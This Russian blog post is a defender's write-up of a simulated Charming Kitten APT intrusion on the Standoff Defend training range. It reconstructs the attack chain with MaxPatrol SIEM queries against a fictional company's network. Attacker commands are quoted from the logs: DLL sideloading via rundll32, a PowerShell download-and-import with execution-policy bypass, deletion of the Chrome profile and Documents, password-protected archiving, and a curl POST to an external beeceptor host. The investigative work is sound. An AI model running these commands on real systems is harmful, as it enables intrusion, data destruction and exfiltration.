---
title: "Полное расследование атаки APT-группировки Charming Kitten с марафона Standoff Defend"
date: 2026-01-18T22:40:38+0300
description: ""
---

Данная статья также опубликована на [хабре](https://habr.com/ru/articles/986696/)

Всем привет! Недавно закрылось расследование атаки APT-группировки Charming Kitten с онлайн марафона, который проходил на [онлайн-полигоне Standoff Defend](https://defend.standoff365.com/), созданный для тренировки синих команд. Сейчас я бы хотел показать решение и полную цепочку, которую нужно было составить

## 1. Данные об инфраструктуре EpsYlon Solutions

Компания является ведущим поставщиком интегрированных IT-решений, которые позволяют клиентам эффективно реализовывать сложные проекты в сфере информационных технологий, учитывая особенности их отрасли. Именно эта компания подверглась атаке.

С полным описанием инфраструктуры компании вы можете познакомиться [тут](https://defend.stand off365.com/battle/31?section=report&tab=materials) уже не доступно :(  

Организационная структура компании bureau.stf
![](bureau.drawio-1.svg)

Организационная структура компании branch.stf
![](branch-users.drawio.svg)

Сетевая схема
![](network-diagram.drawio.svg)

| №   | Наименование подсети              | Адресация        | Описание                                                                 |
| --- | --------------------------------- | ---------------- | ------------------------------------------------------------------------ |
| 1   | UPLINK                            | 10.130.20.0/27   | Внешние, по отношению к компании сети (Internet)                         |
| 2   | DMZ                               | 10.130.20.96/27  | Сегмент, в котором располагаются ресурсы, имеющие доступ во внешние сети |
| 3   | SC Servers                        | 10.130.24.0/24   | Средства защиты информации                                               |
| 4   | SC Users                          | 10.130.24.32/27  | Пользователи средств защиты информации                                   |
| 5   | BUREAU Services                   | 10.130.24.64/27  | Сервисный сегмент                                                        |
| 6   | BUREAU Applications               | 10.130.24.96/27  | Сегмент приложений                                                       |
| 7   | BUREAU DC                         | 10.130.24.128/27 | Сегмент, в котором расположены контроллеры домена                        |
| 8   | BRANCH FreeIPA / ALDPro           | 10.130.24.64/27  | Сегмент контроллера домена                                               |
| 9   | BUREAU Users                      | 10.130.24.192/27 | Пользовательский сегмент                                                 |
| 10  | BUREAU Admins                     | 10.130.24224/27  | Сегмент администраторов                                                  |
| 11  | BRANCH Users                      | 10.166.1.0/27    | Пользовательский сегмент                                                 |
| 12  | BRANCH FreeIPA admins + top users | 10.130.25.32/27  | Пользовательский сегмент                                                 |
| 13  | SERVICES                          | 10.130.25.32/27  | Сервисный сегмент                                                        |
| 14  | VPN                               | 10.130.26.0/27   | VPN сегмент                                                              |


## 2. Список учетных записей пользователей
 Офис bureau.stf

| Имя и фамилия, номер телефона             | Должность, подразделение                       | Учетная запись | Подразделение в Active Directory  | Наименование АРМ       | ОС на АРМ  | Домен      |
| ----------------------------------------- | ---------------------------------------------- | -------------- | --------------------------------- | ---------------------- | ---------- | ---------- |
| Reuben Stephens<br><br>+0(777)952-14-53   | Senior SRV<br><br>it department                | R_Stephens     | Domain Users rdg_access vpn_users | rstephens.bureau.stf   | windows-10 | bureau.stf |
| Fleta Horne<br><br>+0(777)411-83-76       | Junior 2 SRV<br><br>it department              | F_Horne        | Domain Users rdg_access vpn_users | fhorne.bureau.stf      | windows-10 | bureau.stf |
| Randolph Gaines<br><br>+0(777)696-06-87   | Senior WS<br><br>it department                 | R_Gaines       | Domain Users rdg_access vpn_users | rgaines.bureau.stf     | windows-10 | bureau.stf |
| Un Nicholson<br><br>+0(777)918-68-31      | Middle 1 WS<br><br>it department               | U_Nicholson    | Domain Users rdg_access vpn_users | unicholson.bureau.stf  | windows-10 | bureau.stf |
| Tonita Morgan<br><br>+0(777)641-52-62     | Junior 3 OPER<br><br>operators department      | T_Morgan       | Domain Users rdg_access vpn_users | tmorgan.bureau.stf     | windows-10 | bureau.stf |
| Tifany Salazar<br><br>+0(777)840-66-72    | Middle 2 HR<br><br>hr department               | T_Salazar      | Domain Users rdg_access vpn_users | tsalazar.bureau.stf    | windows-10 | bureau.stf |
| Alysa Sharp<br><br>+0(777)249-71-90       | Head of department<br><br>operators department | A_Sharp        | Domain Users rdg_access vpn_users | asharp.bureau.stf      | windows-10 | bureau.stf |
| Yelena Hutchinson<br><br>+0(777)829-10-66 | Junior 1 OPER<br><br>operators department      | Y_Hutchinson   | Domain Users rdg_access vpn_users | yhutchinson.bureau.stf | windows-7  | bureau.stf |
| David David<br><br>+0(777)862-39-03       | Junior 2 HR<br><br>hr department               | D_David        | Domain Users rdg_access vpn_users | ddavid.bureau.stf      | windows-10 | bureau.stf |
| Terisa Hartman<br><br>+0(777)503-93-18    | Director<br><br>top management                 | T_Hartman      | Domain Users rdg_access vpn_users | thartman.bureau.stf    | windows-10 | bureau.stf |
| Francesco Lane<br><br>+0(777)415-57-69    | Senior 1 OPER<br><br>operators department      | F_Lane         | Domain Users rdg_access vpn_users | flane.bureau.stf       | windows-10 | bureau.stf |
| Reed Romero<br><br>+0(777)502-50-19       | Middle 3 OPER<br><br>operators department      | R_Romero       | Domain Users rdg_access vpn_users | rromero.bureau.stf     | windows-7  | bureau.stf |
| Monte Olson<br><br>+0(777)966-22-10       | Junior 3 HR<br><br>hr department               | M_Olson        | Domain Users rdg_access vpn_users | molson.bureau.stf      | windows-10 | bureau.stf |

## 3. Список сервисных учетных записей

Офис bureau.stf

| Учетная запись | Подразделение в Active Directory | Локальная учетная запись | Домен      |
| -------------- | -------------------------------- | ------------------------ | ---------- |
| exchange       | Domain Users                     | exchange_local           | bureau.stf |
| SP_Admin       | Domain Users                     | SP_Admin_local           | bureau.stf |
| SP_Admin       | Domain Users                     | SP_Admin_local           | bureau.stf |
| vpn            | Domain Users                     | vpn_local                | bureau.stf |

## 4. Перечень сервисов

Перечень серверов и рабочих станций

|№|Сегмент|Доменное имя|Операционная система|IP-адрес|Офис|Порты|Описание|
|---|---|---|---|---|---|---|---|
|1|BRANCH FreeIPA admins + top users|lcolon.branch.stf|Astra Linux (64-bit)|10.130.25.37|branch.stf|135, 139, 443, 445, 1720, 3389|Рабочая станция пользователя|
|2|BRANCH FreeIPA admins + top users|rbernard.branch.stf|Astra Linux (64-bit)|10.130.25.36|branch.stf|135, 139, 443, 445, 1720, 3390|Рабочая станция пользователя|
|3|BRANCH FreeIPA admins + top users|rbush.branch.stf|Astra Linux (64-bit)|10.130.25.35|branch.stf|135, 139, 443, 445, 1720, 3391|Рабочая станция пользователя|
|4|BRANCH FreeIPA admins + top users|tchurch.branch.stf|Astra Linux (64-bit)|10.130.25.34|branch.stf|135, 139, 443, 445, 1720, 3392|Рабочая станция пользователя|
|5|FreeIPA / ALDPro|ld.branch.stf|Astra Linux (64-bit)|10.130.24.66|branch.stf|88, 135, 139, 389, 445,443, 464, 593, 636, 1720, 3268, 3269, 3389|LDAP сервер офиса branch.stf|
|6|BRANCH Users|acortez.branch.stf|Astra Linux (64-bit)|10.130.24.3|branch.stf|135, 139, 443, 445, 1720, 3392|Рабочая станция пользователя|
|7|BRANCH Users|ccarrillo.branch.stf|Astra Linux (64-bit)|10.130.24.4|branch.stf|135, 139, 443, 445, 1720, 3393|Рабочая станция пользователя|
|8|BRANCH Users|eriggs.branch.stf|Astra Linux (64-bit)|10.130.24.2|branch.stf|135, 139, 443, 445, 1720, 3394|Рабочая станция пользователя|
|9|BRANCH Users|plewis.branch.stf|Astra Linux (64-bit)|10.130.24.5|branch.stf|135, 139, 443, 445, 1720, 3395|Рабочая станция пользователя|
|10|BUREAU Admins|fhorne.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.228|bureau.stf|135, 139, 443, 445, 1720, 3396|Рабочая станция пользователя|
|11|BUREAU Admins|rgaines.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.226|bureau.stf|135, 139, 443, 445, 1720, 3397|Рабочая станция пользователя|
|12|BUREAU Admins|rstephens.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.229|bureau.stf|135, 139, 443, 445, 1720, 3398|Рабочая станция пользователя|
|13|BUREAU Admins|unicholson.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.227|bureau.stf|135, 139, 443, 445, 1720, 3399|Рабочая станция пользователя|
|14|BUREAU Applications|1c.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24.107|bureau.stf|nan|Сервер 1С|
|15|BUREAU Applications|backup.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24.106|bureau.stf|nan|Сервер резервного копирования данных|
|16|BUREAU Applications|ca.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24.102|bureau.stf|135, 139, 445, 1720, 3389|Active Directory Certificate Services|
|17|BUREAU Applications|exchange.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24.99|bureau.stf|25, 465, 587|Exchange Server|
|18|BUREAU Applications|logc.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24.98|bureau.stf|3389|Сервер сбора логов|
|19|BUREAU Applications|mood.bureau.stf|Ubuntu Linux (64-bit)|10.130.24.103|bureau.stf|80|Портал маркетиногового агенства / Nginx + Orchid CMS + MySQL 8.0|
|20|BUREAU Applications|mssql.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24100|bureau.stf|nan|Система управления базами данных для сервиса Sharepoint|
|21|BUREAU Applications|shpoint.bureau.stf|Microsoft Windows Server 2019 (64-bit)|10.130.24.101|bureau.stf|80, 443|Корпоративный сервер SharePoint|
|22|BUREAU DC|dc.bureau.stf|Microsoft Windows Server 2016 or later (64-bit)|10.130.24.130|bureau.stf|88, 135, 139, 389, 445, 464, 593, 636, 1720, 3268, 3269, 3389|Контроллер домена|
|23|BUREAU DC|dc-2.bureau.stf|Microsoft Windows Server 2016 or later (64-bit)|10.130.24.131|bureau.stf|88, 135, 139, 389, 445, 464, 593, 636, 1720, 3268, 3269, 3389|Резервный контроллер домена|
|24|BUREAU Services|article.bureau.stf|Debian GNU/Linux 11 (64-bit)|10.130.24.69|bureau.stf|80|Внутренняя вики / Apache2 + MySQL|
|25|BUREAU Users|asharp.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.201|bureau.stf|135, 139, 443, 445, 1720, 3399|Рабочая станция пользователя|
|26|BUREAU Users|ddavid.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.194|bureau.stf|135, 139, 443, 445, 1720, 3400|Рабочая станция пользователя|
|27|BUREAU Users|flane.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.197|bureau.stf|135, 139, 443, 445, 1720, 3401|Рабочая станция пользователя|
|28|BUREAU Users|molson.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.195|bureau.stf|135, 139, 443, 445, 1720, 3402|Рабочая станция пользователя|
|29|BUREAU Users|rromero.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.198|bureau.stf|135, 139, 443, 445, 1720, 3403|Рабочая станция пользователя|
|30|BUREAU Users|thartman.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.202|bureau.stf|135, 139, 443, 445, 1720, 3404|Рабочая станция пользователя|
|31|BUREAU Users|tmorgan.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.199|bureau.stf|135, 139, 443, 445, 1720, 3405|Рабочая станция пользователя|
|32|BUREAU Users|tsalazar.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.196|bureau.stf|135, 139, 443, 445, 1720, 3406|Рабочая станция пользователя|
|33|BUREAU Users|yhutchinson.bureau.stf|Microsoft Windows 10 (64-bit)|10.130.24.200|bureau.stf|135, 139, 443, 445, 1720, 3407|Рабочая станция пользователя|
|34|DMZ|bind.bureau.stf|Ubuntu Linux (64-bit)|10.130.20.98|bureau.stf|53, 8053|DNS Сервер / Bind latest|
|35|DMZ|courses.bureau.stf|Debian GNU/Linux 11 (64-bit)|10.130.20.104|bureau.stf|80|Платформа онлайн курсов / Apache2 + MariaDB|
|36|DMZ|jumphost.branch.stf|Debian GNU/Linux 11 (64-bit)|10.130.20.100|bureau.stf|22|Джамп хост для доступа в инфраструктуру / Remmina|
|37|DMZ|landing.bureau.stf|Debian GNU/Linux 11 (64-bit)|10.130.20.105|bureau.stf|80|Лэндинговая страница компании / Nginx + Mariadb|
|38|DMZ|vpn.bureau.stf|Ubuntu Linux (64-bit)|10.130.20.99|bureau.stf|443|Сервер OpenVPN|


## 5. Го расследовать

Ближневосточная кибергруппировка (предположительно, прогосударственная) смогла добраться до целевого устройства и провести тщательную разведку. Мы зафиксировали подозрительную активность на этапе коммуникации с управляющим сервером. Попробуйте разобраться, что удалось украсть преступникам.

PDQL https://help.ptsecurity.com/ru-RU/projects/mp10/27.4/help/1675602955
инструкция по созданию отчета https://help.standoff365.com/ru-RU/8820264715/portal
### Первые шаги

В папке C:\Users\Public найден архив с названием Documents.7z. Есть подозрение, что кто-то проводил эксфильтрацию данных на рабочей станции tmorgan.bureau.stf.
Атака произошла 11.03.2025.

Как провести расследование?
Чтобы провести расследование атаки и оформить отчёт, изучите инструкцию.
Для этого расследования хватит MaxPatrol SIEM — там все нужные данные
Поле «Узел»
Укажите IP-адрес или FQDN (полное доменное имя) хоста, на котором зафиксированы несанкционированные действия.
Форматы ввода:
* Для IP-адреса: только цифры и точки (xxx.xxx.xxx.xxx)
* Пример: 192.168.1.1, 10.0.0.25
* Для FQDN: доменное имя в формате host.example.com (без http://, https:// или пробелов). Пример: server01.corp.local, proxy.company.org

___

Поставим нужное время
![](date-configure.png)

Соберем данные: 
* папка и файл: C:\Users\Public\Documents.7z
* рабочая станция: tmorgan.bureau.stf
* tmorgan.bureau.stf (10.130.24.199)
* скорее всего будет использован 7z

```sql
event_src.host = "tmorgan.bureau.stf" AND subject.process.name = "7z.exe" OR object.process.name = "7z.exe"
```

![](7z.png)
Первое что мы находим это алерт 17:08:26 "User ptadmin started suspicious process 7z.exe on host tmorgan.bureau.stf"

Смотрим на артефакты и на [таблицу заполнение отчета о расследовании атаки](https://help.standoff365.com/ru-RU/9107435147/portal). 
> При выборе типа артефакта необходимо использовать таблицу приоритетов, приведенную ниже. Приоритетные типы расположены в верхней части таблицы, менее приоритетные — в нижней.

![](artifacts.png)
 
Первое что мы выделим это абсолютный путь (а именно с C:\Users\Public\Documents.7z), потому что ни URL, ни взаимодействия с реестром пока что не было, ip адрес мог быть если бы этот Documents.7z откуда-нибудь скачивался, но такого не было. 

![](first-step.png)

```bash
7z  a -t7z -pp@ss -r0 C:\Users\Public\Documents.7z C:\Users\Public\Documents
```
Сама команда добавила в архив Documents.7z с паролем p@ss все файлы из директории C:\Users\Public\Documents

Рассмотрим подробнее команды которые были выполнены
```sql
event_src.host = "tmorgan.bureau.stf" AND object.process.cmdline contains "Documents"
```

![](cmdline-contains-Documents.png)

также можно заметить странные `object.process.chain` ([Цепочки порождения процессов](https://help.ptsecurity.com/ru-RU/projects/mp10/26.0/help/4376760459))
Становиться ясно, что

* 16:17:11 
cmd.exe ← rundll32.exe ← agent.exe: `cmd.exe /c dir & del /q Documents & cd Documents & mkdir NewFolder`
* 16:23:57
исполнение скрипт блоков `powerhuntshares.psm1`
* 17:08:26
cmd.exe ← rundll32.exe ← agent.exe: `cmd.exe /c echo password: p@ss & 7z a -t7z -pp@ss -r0 %PUBLIC%\Documents.7z %PUBLIC%\Documents`
из которой получился
7z.exe ← cmd.exe ← rundll32.exe ← agent.exe `7z  a -t7z -pp@ss -r0 C:\Users\Public\Documents.7z C:\Users\Public\Documents`

т.е. то что мы нашли выше - это середина инцидента. Все началось с какого-то agent.exe. Нужно постепенно дойти до него.
## Спускаемся назад

```sql
event_src.host = "tmorgan.bureau.stf" AND object.process.cmdline contains "agent"
```

![](step-back-1.png)
* 15:40:09
agent.exe исполняет команду `rundll32.exe "C:\Program Files\Standoff\Agent\archer_toxic.windows_mHh1BcR.dll",sideloading_dispatcher -t de6be34b-ea8a-4198-b3bf-14a91e5362a9 -c 10.130.24.199`

Видим что используется инструмент Archer Toxic

```sql
event_src.host = "tmorgan.bureau.stf" AND body contains "agent.exe"
```

![](agent.png)

Можем предполагать что agent.exe запустился примерно в 14:47:58, после чего rundll32.exe открыл соединение для злоумышленника.

## Продолжаем

Теперь пора выстроить всю цепочку действий
- 14:47:58
tcp connection of `agent.exe`
- 15:40:08
The process agent.exe created the file archer_toxic.windows_mhh1bcr.dll on host tmorgan.bureau.stf (`c:\program files\standoff\agent\archer_toxic.windows_mhh1bcr.dll`)
- 15:40:09
видно использование инструмента archer toxic
```shell
rundll32.exe "C:\Program Files\Standoff\Agent\archer_toxic.windows_mHh1BcR.dll",sideloading_dispatcher -t de6be34b-ea8a-4198-b3bf-14a91e5362a9 -c 10.130.24.199
```
- 15:40:10
start tcp connections 
- 15:45:50
```shell
cmd.exe /c whoami
```
![](commands-executed.png)
- 15:50:31
```shell
cmd.exe /c net view & ping -n 1 8.8.8.8
```
- 15:50:31
```shell
net view
```
- 15:52:18
cmd.exe /C "net share > network_shares.txt"
![](network_shares.txt.png)
- 16:00:59
```shell
cmd.exe /c hostname
```
* 16:17:11
```shell
cmd.exe /c dir & del /q Documents & cd Documents & mkdir NewFolder
```
* 16:23:51
The user ptadmin attempted to run the script "powerhuntshares.psm1" on host tmorgan.bureau.stf
```shell
powershell.exe -Command " Set-ExecutionPolicy -Scope Process Bypass -Force ; Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/NetSPI/PowerHuntShares/main/PowerHuntShares.psm1' -OutFile PowerHuntShares.psm1 ; Import-Module .\PowerHuntShares.psm1" ; Invoke-HuntSMBShares -Threads 100 -OutputDirectory c:/temp/test
```
- 16:23:57
powerhuntshares.psm1 executed
- 16:39:43
An attempt to query the registry is detected on host tmorgan.bureau.stf
```shell
cmd.exe /c "reg query HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths > typed_paths.txt"
```
- 16:47:13
The user ptadmin attempted to run the script "security_software_discovery.vbs" on host tmorgan.bureau.stf
```shell
cmd.exe /c cscript security_software_discovery.vbs
```
- 16:58:54
```shell
cmd.exe /c cd "%LOCALAPPDATA%\Google\Chrome\User Data" & rd /s /q Default
```
- 17:08:21
The process `agent.exe` created the file `7z.dll` on host tmorgan.bureau.stf
* 17:08:26
User ptadmin started suspicious process 7z.exe on host tmorgan.bureau.stf
```shell
7z a -t7z -pp@ss -r0 C:\Users\Public\Documents.7z C:\Users\Public\Documents
```
The process 7z.exe loaded the module 7z.dll on host tmorgan.bureau.stf
__User ptadmin ran malicious code by placing library 7z.dll next to legitimate application 7z.exe and starting this application__
Attempted security breach by the user ptadmin who started process rundll32.exe and created file 7z.dll on the host tmorgan.bureau.stf
![](7z-things.png)
- 17:19:06
```shell
cmd.exe /c curl -X POST -d "id=123" -d "command=get" https://testtest.free.beeceptor.com --user-agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
```
- 17:19:09
IP addresses are resolved for host testtest.free.beeceptor.com on host tmorgan.bureau.stf
testtest.free.beeceptor.com - 159.89.140.122
- 17:21:52
The process agent.exe created the file standard_encoding.ps1 on host tmorgan.bureau.stf
- 17:21:53
standard_encoding.ps1 executed
![](st-enc-script.png)
- 17:21:55
standardenc.free.beeceptor.com - 159.89.140.122
## Как выстраивался чейн
Несколько техник которыми я воспользовался, чтобы выстроить всю цепочку:
- Следование по чейну через айди процессов
Здесь более подробно: https://habr.com/ru/companies/pt/articles/719438/ и вот https://pt-corp.storage.yandexcloud.net/upload/corporate/ru-ru/webinars/ics/prezentaciya-rassledovanie-incidentov-s-maxpatrol-siem.pdf
Чейн процесса - это вот такая штука "rundll32.exe ← agent.exe"
Чаще всего она оставалась такой и хакер делал все свои действия из нее
при использовании какой-нибудь утилиты чейн расширялся. К примеру вот:
![](chain-thing.png)

![](process-ids-usage.png)

если бы нашли процесс только с чейном "hostname.exe ← cmd.exe ← rundll32.exe ← agent.exe"
![](process-and-parent-ids.png)
то смогли бы перейти к родительскому процессу: найдя `object.process.parent.id: 884`, создаем фильтр ```
```sql
event_src.host = "tmorgan.bureau.stf" AND object.process.id = 884
```
и получаем все команды, исполненные из родительского.

- каждая команда запускалась без `-WindowStyle Hidden`, поэтому она "прикреплялась" к еще одному процессу - созданию окна выполнения команды 

![](conhost-thing.png)
- Хорошим советом будет пользоваться корреляцией  
- убираем tcp конекты, когда мешают с помощью `object != "connection"`,  
- curl обращается в интернет, а это значит нельзя забывать про dns запросы при обращении на какие-то ресурсы (ip адрес как артефакт)
- Пользоваться таблицей приоритетов
## Все шаги расследования и результаты
![](full-chain.png)
Сначала я думал что нужно выстраивать шаги с самого начала атаки, но потом разобрался, что подходит любой - главное чтобы он был правильным

![](victory.png)
Вполне себе неплохая атака из 12 шагов, подкрепил знания продукта MP SIEM от позитивов 
